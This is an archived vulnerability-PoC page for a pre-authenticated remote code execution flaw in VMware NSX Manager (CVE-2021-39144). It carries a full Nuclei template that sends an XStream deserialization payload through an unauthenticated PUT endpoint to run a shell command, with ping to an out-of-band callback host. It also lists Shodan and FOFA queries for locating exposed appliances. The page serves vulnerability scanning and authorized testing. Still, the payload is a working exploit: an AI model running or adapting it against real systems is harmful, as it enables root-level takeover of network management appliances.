---
title: 'vmware-nsx-stream-rce: VMware NSX Manager XStream Pre-authenticated Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: vmware
product: VMware NSX
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-nsx-stream-rce.yaml
biupoc_url: https://poc.biu.life/ti/L6eN-zIGw03d7E5VzQwBYhSNhLAR4iBSu_hdDPbBxHiOqpL2W366YfvUVHKDVUPrTSMbMdvUDEgah-8cMvYmA-CwnAqtFkG7GyV2Q5WTFOrnRTL_T6QAm-Eg4wItspIg0YtMXSOe4sX9
references:
- https://summoning.team/blog/vmware-nsx-manager-rce-cve-2021-39144-cve-2022-31678/
- https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/linux/http/vmware_nsxmgr_xstream_rce_cve_2021_39144.rb
- https://nvd.nist.gov/vuln/detail/cve-2021-39144
- https://www.rapid7.com/db/modules/exploit/linux/http/vmware_nsxmgr_xstream_rce_cve_2021_39144/
- https://srcincite.io/blog/2022/10/25/eat-what-you-kill-pre-authenticated-rce-in-vmware-nsx-manager.html
- https://lab.wallarm.com/vmware-nsx-manager-vulnerabilities-being-actively-exploited-in-the-wild/
- https://www.vmware.com/security/advisories/VMSA-2022-0027.html
- https://securityaffairs.com/143172/hacking/vmware-nsx-manager-bugs-attacks.html
- https://thehackernews.com/2022/10/vmware-releases-patch-for-critical-rce.html
- https://www.rapid7.com/blog/post/2022/10/27/cve-2021-39144-vmware-cloud-foundation-unauthenticated-remote-code-execution/
---

# vmware-nsx-stream-rce: VMware NSX Manager XStream Pre-authenticated Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/L6eN-zIGw03d7E5VzQwBYhSNhLAR4iBSu_hdDPbBxHiOqpL2W366YfvUVHKDVUPrTSMbMdvUDEgah-8cMvYmA-CwnAqtFkG7GyV2Q5WTFOrnRTL_T6QAm-Eg4wItspIg0YtMXSOe4sX9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VMware NSX
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware Cloud Foundation (NSX-V) contains a remote code execution vulnerability via XStream open source library.VMware has evaluated the severity of this issue to be in the Critical severity range with a maximum CVSSv3 base score of 9.8.Due to an unauthenticated endpoint that leverages XStream for input serialization in VMware Cloud Foundation (NSX-V),a malicious actor can get remote code execution in the context of 'root' on the appliance.VMware Cloud Foundation 3.x and more specific NSX Manager Data Center for vSphere up to and including version 6.4.13are vulnerable to Remote Command Injection.

## PoC

```yaml
id: vmware-nsx-stream-rce

info:
  name: VMware NSX Manager XStream Pre-authenticated Remote Code Execution
  author: _0xf4n9x_
  severity: high
  description: |
    VMware Cloud Foundation (NSX-V) contains a remote code execution vulnerability via XStream open source library.
    VMware has evaluated the severity of this issue to be in the Critical severity range with a maximum CVSSv3 base score of 9.8.
    Due to an unauthenticated endpoint that leverages XStream for input serialization in VMware Cloud Foundation (NSX-V),
    a malicious actor can get remote code execution in the context of 'root' on the appliance.
    VMware Cloud Foundation 3.x and more specific NSX Manager Data Center for vSphere up to and including version 6.4.13
    are vulnerable to Remote Command Injection.
  reference:
    - https://www.vmware.com/security/advisories/VMSA-2022-0027.html
    - https://kb.vmware.com/s/article/89809
    - https://srcincite.io/blog/2022/10/25/eat-what-you-kill-pre-authenticated-rce-in-vmware-nsx-manager.html
    - https://attackerkb.com/topics/ngprN6bu76/cve-2021-39144
    - https://github.com/rapid7/metasploit-framework/pull/17222
  classification:
    cwe-id: CWE-78,CWE-502
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"VMware Appliance Management"
    fofa-query: title="VMware Appliance Management"
  tags: vmware,xstream,rce,msf,intrusive,vuln
variables:
  lowerrstr: "{{to_lower(rand_text_alpha(6))}}"

http:
  - raw:
      - |-
        PUT /api/2.0/services/usermgmt/password/{{lowerrstr}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/xml

        <sorted-set>
          <string>foo</string>
          <dynamic-proxy>
            <interface>java.lang.Comparable</interface>
            <handler class="java.beans.EventHandler">
              <target class="java.lang.ProcessBuilder">
                <command>
                  <string>bash</string>
                  <string>-c</string>
                  <string>ping {{os}}.{{interactsh-url}}</string>
                </command>
              </target>
              <action>start</action>
            </handler>
          </dynamic-proxy>
        </sorted-set>

    payloads:
      os:
        - '-c 3 lin'
        - '-n 3 win'
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "dns"

      - type: word
        part: body
        words:
          - 'deceptive request routing'

      - type: status
        status:
          - 400
# digest: 490a00463044022039ce484b8a14d10acf343ba146e02b8801868a45fe60f3337e3d3e1e603f5bef02207aaf00475a18bfbc28cca4829722e94ae9801a291660e43a00167b01bb030553:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vmware-nsx-stream-rce-vmware-nsx-manager-xstream-pre-authenticated-remote-code-execution.yaml`](../../pocs/2025/2025_vmware-nsx-stream-rce-vmware-nsx-manager-xstream-pre-authenticated-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-nsx-stream-rce.yaml
- https://summoning.team/blog/vmware-nsx-manager-rce-cve-2021-39144-cve-2022-31678/
- https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/linux/http/vmware_nsxmgr_xstream_rce_cve_2021_39144.rb
- https://nvd.nist.gov/vuln/detail/cve-2021-39144
- https://www.rapid7.com/db/modules/exploit/linux/http/vmware_nsxmgr_xstream_rce_cve_2021_39144/
- https://srcincite.io/blog/2022/10/25/eat-what-you-kill-pre-authenticated-rce-in-vmware-nsx-manager.html
- https://lab.wallarm.com/vmware-nsx-manager-vulnerabilities-being-actively-exploited-in-the-wild/
- https://www.vmware.com/security/advisories/VMSA-2022-0027.html
- https://securityaffairs.com/143172/hacking/vmware-nsx-manager-bugs-attacks.html
- https://thehackernews.com/2022/10/vmware-releases-patch-for-critical-rce.html
- https://www.rapid7.com/blog/post/2022/10/27/cve-2021-39144-vmware-cloud-foundation-unauthenticated-remote-code-execution/
